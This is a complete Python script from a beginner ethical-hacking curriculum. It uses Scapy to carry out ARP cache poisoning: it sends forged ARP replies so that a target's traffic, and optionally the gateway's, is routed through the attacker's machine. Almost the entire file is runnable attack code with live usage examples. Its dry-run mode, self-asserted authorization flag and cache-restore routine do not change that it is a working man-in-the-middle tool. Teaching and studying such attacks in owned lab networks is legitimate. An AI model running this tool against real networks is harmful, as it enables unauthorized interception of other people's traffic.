#!/usr/bin/env python3
"""
arp_spoof_lab.py -- Educational ARP Spoofing / ARP Cache Poisoning Tool
=========================================================================

PROJECT 18 of a beginner "ethical hacking" curriculum: "Simple ARP
Spoofing Attack".

WHAT THIS TOOL DOES
--------------------
ARP (Address Resolution Protocol) maps IP addresses to MAC addresses on
a local network. Devices trust ARP replies even when they did not send
a corresponding ARP request ("gratuitous ARP"), and there is no
authentication built into the protocol. This tool exploits that trust
by sending forged ("spoofed") ARP replies to:

  1. The TARGET machine, telling it: "the gateway's IP address lives at
     MY (attacker's) MAC address".
  2. Optionally, the GATEWAY, telling it: "the target's IP address
     lives at MY (attacker's) MAC address".

This poisons both devices' ARP caches so that traffic between them is
instead routed through the attacker's machine first (a classic
Man-in-the-Middle / MITM position on a LAN).

SCOPE -- READ THIS
-------------------
This tool performs ONLY ARP cache poisoning and ARP cache restoration.
It intentionally does NOT:
  - sniff/capture traffic,
  - enable IP forwarding for you,
  - intercept, read, modify, or relay any victim traffic content,
  - harvest credentials or do anything beyond manipulating ARP tables.

Those are separate topics for separate, clearly-labeled lessons. This
project is scoped narrowly to teach the ARP poisoning mechanism itself.

SAFETY FEATURES (do not remove these when adapting the code)
--------------------------------------------------------------
  * --dry-run       : Only prints the ARP packets that WOULD be sent.
                       No packets touch the network. Works without root.
  * --i-have-authorization : Required to run in LIVE (non-dry-run) mode.
                       Omitting it causes the tool to refuse to run live
                       and print a legal warning instead.
  * --restore       : Sends correct (truthful) ARP replies to restore
                       the real IP->MAC mappings on target/gateway.
  * SIGINT/SIGTERM handler : Ctrl+C (or a kill signal) during a live
                       spoofing run always attempts to restore the ARP
                       caches of the target (and gateway, if poisoned)
                       before the process exits.

LEGAL
-----
Only run this in LIVE mode against devices and networks you OWN or have
EXPLICIT WRITTEN AUTHORIZATION to test. See README.md "Legal & Ethical
Use" section. Unauthorized use may violate computer crime / wiretap
laws in your jurisdiction.

USAGE EXAMPLES
---------------
  # Safe, no-network, no-root dry run (recommended first step):
  python3 arp_spoof_lab.py --dry-run --target 192.168.56.10 \\
      --gateway 192.168.56.1 --iface eth1

  # Live run (requires root + explicit authorization flag):
  sudo python3 arp_spoof_lab.py --target 192.168.56.10 \\
      --gateway 192.168.56.1 --iface eth1 --i-have-authorization

  # Live run, also poisoning the gateway's cache (full bidirectional MITM):
  sudo python3 arp_spoof_lab.py --target 192.168.56.10 \\
      --gateway 192.168.56.1 --iface eth1 --i-have-authorization \\
      --bidirectional

  # Manually restore ARP caches (e.g. if a previous run crashed):
  sudo python3 arp_spoof_lab.py --target 192.168.56.10 \\
      --gateway 192.168.56.1 --iface eth1 --i-have-authorization --restore
"""

import argparse
import signal
import sys
import time

# Scapy is imported lazily (after argument parsing) so that --help and
# --dry-run argument-parsing logic can be exercised in environments
# where scapy might emit noisy warnings, and so that import errors are
# reported clearly rather than as an opaque traceback.
try:
    from scapy.all import ARP, Ether, srp, send, sendp, getmacbyip, conf  # noqa: E402
    SCAPY_AVAILABLE = True
    SCAPY_IMPORT_ERROR = None
except Exception as exc:  # pragma: no cover - exercised only when scapy missing
    SCAPY_AVAILABLE = False
    SCAPY_IMPORT_ERROR = exc


LEGAL_WARNING = """
################################################################################
#                                                                              #
#   LEGAL & ETHICAL WARNING                                                   #
#                                                                              #
#   ARP spoofing / ARP cache poisoning intercepts network traffic flow on     #
#   a LAN. Running this tool in LIVE mode against any device, network, or     #
#   organization that you do NOT own and do NOT have EXPLICIT WRITTEN         #
#   AUTHORIZATION to test is ILLEGAL in most jurisdictions (analogous to      #
#   unauthorized computer access / wiretapping laws, e.g. the U.S. Computer   #
#   Fraud and Abuse Act, the UK Computer Misuse Act, and similar statutes     #
#   elsewhere) and may additionally violate civil law and terms of service.   #
#                                                                              #
#   Use this tool ONLY on a lab network you own (e.g. an isolated            #
#   VirtualBox/VMware host-only network) or a network for which you hold     #
#   explicit written authorization to perform security testing.              #
#                                                                              #
#   By passing --i-have-authorization you are asserting that this is the     #
#   case. The author(s) of this educational tool accept no responsibility    #
#   for misuse.                                                              #
#                                                                              #
################################################################################
"""


class ArpSpoofLab:
    """Encapsulates the ARP poisoning / restoration logic."""

    def __init__(self, target_ip, gateway_ip, iface, dry_run=False,
                 bidirectional=False, interval=2.0, verbose=True):
        self.target_ip = target_ip
        self.gateway_ip = gateway_ip
        self.iface = iface
        self.dry_run = dry_run
        self.bidirectional = bidirectional
        self.interval = interval
        self.verbose = verbose

        # MAC addresses are resolved lazily. In --dry-run mode we never
        # need real MACs (no live traffic), so we use clearly-fake
        # placeholder MACs to make the printed output deterministic and
        # testable without a network or root privileges.
        self.attacker_mac = None
        self.target_mac = None
        self.gateway_mac = None

        # Tracks whether we have actually sent poison packets, so the
        # restore-on-exit handler knows what (if anything) to clean up.
        self._poison_sent_to_target = False
        self._poison_sent_to_gateway = False

    # ------------------------------------------------------------------
    # MAC address resolution
    # ------------------------------------------------------------------
    def resolve_macs(self):
        """Resolve the attacker's own MAC and the target/gateway MACs.

        In --dry-run mode we fabricate placeholder values so the whole
        code path can be exercised without root privileges or a live
        network/ARP exchange.
        """
        if self.dry_run:
            self.attacker_mac = "DE:AD:BE:EF:00:01"
            self.target_mac = "AA:AA:AA:AA:AA:AA"
            self.gateway_mac = "BB:BB:BB:BB:BB:BB"
            return

        # Live mode: use Scapy to find the real MAC addresses.
        self.attacker_mac = get_if_hwaddr_safe(self.iface)
        self.target_mac = self._get_mac(self.target_ip)
        self.gateway_mac = self._get_mac(self.gateway_ip)

        if self.target_mac is None:
            raise RuntimeError(
                f"Could not resolve MAC address for target {self.target_ip}. "
                "Is it online and reachable on this interface?"
            )
        if self.gateway_mac is None:
            raise RuntimeError(
                f"Could not resolve MAC address for gateway {self.gateway_ip}. "
                "Is it online and reachable on this interface?"
            )

    def _get_mac(self, ip):
        """Resolve a single IP's MAC address via an ARP request (live mode only)."""
        answered, _ = srp(
            Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
            timeout=3,
            iface=self.iface,
            verbose=0,
        )
        for _, received in answered:
            return received.hwsrc
        return None

    # ------------------------------------------------------------------
    # Packet construction
    # ------------------------------------------------------------------
    def _build_poison_packet(self, victim_ip, victim_mac, spoofed_ip):
        """Build a single spoofed ARP "is-at" reply.

        Tells `victim_ip` (at `victim_mac`) that `spoofed_ip` is located
        at the attacker's MAC address (op=2, "is-at" / ARP reply).
        """
        return ARP(
            op=2,                 # 2 = is-at (ARP reply)
            pdst=victim_ip,        # who we are lying to
            hwdst=victim_mac,      # their real MAC, so it's unicast not broadcast
            psrc=spoofed_ip,       # the IP we are impersonating
            hwsrc=self.attacker_mac,  # our MAC -- the lie
        )

    def _build_restore_packet(self, victim_ip, victim_mac, real_ip, real_mac):
        """Build a truthful ARP reply that restores the correct mapping."""
        return ARP(
            op=2,
            pdst=victim_ip,
            hwdst=victim_mac,
            psrc=real_ip,
            hwsrc=real_mac,
        )

    # ------------------------------------------------------------------
    # Actions
    # ------------------------------------------------------------------
    def poison_once(self):
        """Send one round of spoofed ARP replies."""
        packets = []

        # Tell the TARGET that the gateway's IP is at our MAC.
        pkt_to_target = self._build_poison_packet(
            victim_ip=self.target_ip,
            victim_mac=self.target_mac,
            spoofed_ip=self.gateway_ip,
        )
        packets.append(("target", pkt_to_target))

        if self.bidirectional:
            # Tell the GATEWAY that the target's IP is at our MAC.
            pkt_to_gateway = self._build_poison_packet(
                victim_ip=self.gateway_ip,
                victim_mac=self.gateway_mac,
                spoofed_ip=self.target_ip,
            )
            packets.append(("gateway", pkt_to_gateway))

        for label, pkt in packets:
            self._emit(pkt, f"[POISON -> {label}]")

        self._poison_sent_to_target = True
        if self.bidirectional:
            self._poison_sent_to_gateway = True

    def restore(self):
        """Send truthful ARP replies to undo the poisoning."""
        if self.verbose:
            print("[*] Restoring ARP caches to correct mappings...")

        # Restore the target's cache: gateway IP really is at gateway MAC.
        pkt_restore_target = self._build_restore_packet(
            victim_ip=self.target_ip,
            victim_mac=self.target_mac,
            real_ip=self.gateway_ip,
            real_mac=self.gateway_mac,
        )
        self._emit(pkt_restore_target, "[RESTORE -> target]", count=4)

        if self.bidirectional or self._poison_sent_to_gateway:
            # Restore the gateway's cache: target IP really is at target MAC.
            pkt_restore_gateway = self._build_restore_packet(
                victim_ip=self.gateway_ip,
                victim_mac=self.gateway_mac,
                real_ip=self.target_ip,
                real_mac=self.target_mac,
            )
            self._emit(pkt_restore_gateway, "[RESTORE -> gateway]", count=4)

        if self.verbose:
            print("[*] ARP caches restored.")

    # ------------------------------------------------------------------
    # Low-level send / print
    # ------------------------------------------------------------------
    def _emit(self, pkt, label, count=1):
        """Either print (dry-run) or actually send (live) an ARP packet."""
        if self.dry_run:
            print(f"{label} DRY-RUN (not sent): {self._describe(pkt)}")
            return

        for _ in range(count):
            send(pkt, iface=self.iface, verbose=0)
        if self.verbose:
            print(f"{label} sent: {self._describe(pkt)}")

    @staticmethod
    def _describe(pkt):
        return (
            f"ARP op={pkt.op} psrc={pkt.psrc} hwsrc={pkt.hwsrc} "
            f"pdst={pkt.pdst} hwdst={pkt.hwdst}"
        )


def get_if_hwaddr_safe(iface):
    """Wrapper around scapy's get_if_hwaddr with a friendlier error."""
    from scapy.all import get_if_hwaddr
    try:
        return get_if_hwaddr(iface)
    except Exception as exc:
        raise RuntimeError(
            f"Could not get MAC address for interface '{iface}': {exc}"
        )


# ----------------------------------------------------------------------
# Signal handling: ALWAYS restore on Ctrl+C / termination during a live
# poisoning loop.
# ----------------------------------------------------------------------
_lab_instance_for_signal_handler = None


def _signal_handler(signum, frame):
    print(f"\n[!] Caught signal {signum}. Attempting to restore ARP caches before exit...")
    lab = _lab_instance_for_signal_handler
    if lab is not None and not lab.dry_run:
        try:
            lab.restore()
        except Exception as exc:
            print(f"[!] Error while restoring ARP caches: {exc}", file=sys.stderr)
    print("[*] Exiting.")
    sys.exit(0)


def install_signal_handlers(lab):
    global _lab_instance_for_signal_handler
    _lab_instance_for_signal_handler = lab
    signal.signal(signal.SIGINT, _signal_handler)
    signal.signal(signal.SIGTERM, _signal_handler)


# ----------------------------------------------------------------------
# Argument parsing
# ----------------------------------------------------------------------
def build_arg_parser():
    parser = argparse.ArgumentParser(
        prog="arp_spoof_lab.py",
        description=(
            "Educational ARP Spoofing / ARP Cache Poisoning tool (Scapy-based). "
            "Teaches how ARP cache poisoning / MITM attacks work on a LAN, for "
            "use ONLY on networks/devices you own or are explicitly authorized "
            "to test. See README.md for full details."
        ),
        epilog=LEGAL_WARNING,
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument(
        "--target", "-t", required=True, metavar="IP",
        help="IP address of the target machine whose ARP cache will be poisoned.",
    )
    parser.add_argument(
        "--gateway", "-g", required=True, metavar="IP",
        help="IP address of the gateway/router the target normally talks to.",
    )
    parser.add_argument(
        "--iface", "-i", required=True, metavar="IFACE",
        help="Network interface to use (e.g. eth0, en0, wlan0).",
    )
    parser.add_argument(
        "--bidirectional", action="store_true",
        help=(
            "Also poison the GATEWAY's ARP cache (telling it the target's IP "
            "is at the attacker's MAC), for a full bidirectional MITM position. "
            "Without this flag, only the target's cache is poisoned."
        ),
    )
    parser.add_argument(
        "--interval", type=float, default=2.0, metavar="SECONDS",
        help="Seconds to wait between repeated poisoning packets (default: 2.0).",
    )
    parser.add_argument(
        "--count", type=int, default=0, metavar="N",
        help=(
            "Number of poisoning rounds to send before stopping automatically "
            "(default: 0, meaning run forever until Ctrl+C). Ignored with --restore."
        ),
    )
    parser.add_argument(
        "--restore", action="store_true",
        help=(
            "Instead of poisoning, send correct ARP replies to restore the "
            "target's (and gateway's, if --bidirectional) ARP cache, then exit."
        ),
    )
    parser.add_argument(
        "--dry-run", action="store_true",
        help=(
            "Print the ARP packets that WOULD be sent, without sending any "
            "real packets and without requiring root privileges or a live "
            "network. Use this to safely read/test the tool's logic."
        ),
    )
    parser.add_argument(
        "--i-have-authorization", action="store_true", dest="i_have_authorization",
        help=(
            "REQUIRED to run in LIVE (non-dry-run) mode. By passing this flag "
            "you assert that you own this network/these devices, or hold "
            "explicit written authorization to test them. See the legal "
            "warning below and README.md."
        ),
    )
    parser.add_argument(
        "--quiet", "-q", action="store_true",
        help="Suppress informational output (errors/warnings still print).",
    )
    return parser


def main(argv=None):
    parser = build_arg_parser()
    args = parser.parse_args(argv)

    # ------------------------------------------------------------------
    # Safety gate #1: refuse to run live without explicit authorization.
    # This check happens BEFORE any scapy import issues or privilege
    # checks matter, and before any packet is ever constructed for live
    # sending, so the refusal is unconditional and cannot be bypassed by
    # environment quirks.
    # ------------------------------------------------------------------
    if not args.dry_run and not args.i_have_authorization:
        print(LEGAL_WARNING, file=sys.stderr)
        print(
            "[REFUSED] Live mode requires the --i-have-authorization flag.\n"
            "This flag is an explicit assertion that you own this network/these\n"
            "devices or hold written authorization to test them.\n\n"
            "To proceed safely without a network/root, try:\n"
            "    python3 arp_spoof_lab.py --dry-run --target <ip> --gateway <ip> --iface <iface>\n",
            file=sys.stderr,
        )
        return 2

    # ------------------------------------------------------------------
    # Safety gate #2: scapy must be importable for any LIVE action.
    # Dry-run can still proceed even if scapy failed to import... but
    # since scapy.all.ARP is used for the packet objects in all modes
    # (including dry-run, for faithful/representative output), we need
    # scapy either way. If it's missing, fail clearly with guidance.
    # ------------------------------------------------------------------
    if not SCAPY_AVAILABLE:
        print(
            f"[ERROR] Scapy is not available ({SCAPY_IMPORT_ERROR}).\n"
            "Install it with: pip install -r requirements.txt\n",
            file=sys.stderr,
        )
        return 3

    if not args.dry_run:
        print(LEGAL_WARNING)

    lab = ArpSpoofLab(
        target_ip=args.target,
        gateway_ip=args.gateway,
        iface=args.iface,
        dry_run=args.dry_run,
        bidirectional=args.bidirectional,
        interval=args.interval,
        verbose=not args.quiet,
    )

    # Install the Ctrl+C / SIGTERM handler BEFORE any live poisoning
    # starts, so an interrupt at any point still triggers a restore.
    install_signal_handlers(lab)

    try:
        lab.resolve_macs()
    except RuntimeError as exc:
        print(f"[ERROR] {exc}", file=sys.stderr)
        return 4

    if args.restore:
        lab.restore()
        return 0

    if lab.verbose:
        mode = "DRY-RUN" if args.dry_run else "LIVE"
        print(f"[*] Starting ARP poisoning ({mode} mode).")
        print(f"    Target : {args.target} (mac={lab.target_mac})")
        print(f"    Gateway: {args.gateway} (mac={lab.gateway_mac})")
        print(f"    Iface  : {args.iface}")
        print(f"    Bidirectional: {args.bidirectional}")
        print("    Press Ctrl+C to stop and automatically restore ARP caches.\n")

    rounds = 0
    try:
        while True:
            lab.poison_once()
            rounds += 1
            if args.count and rounds >= args.count:
                break
            time.sleep(args.interval)
    except KeyboardInterrupt:
        # Normally caught by the signal handler installed above, which
        # calls sys.exit(0) itself; this except is a defensive fallback.
        pass
    finally:
        if not args.dry_run:
            lab.restore()
        elif lab.verbose:
            print("[*] Dry-run complete. No packets were sent; nothing to restore.")

    return 0


if __name__ == "__main__":
    sys.exit(main())
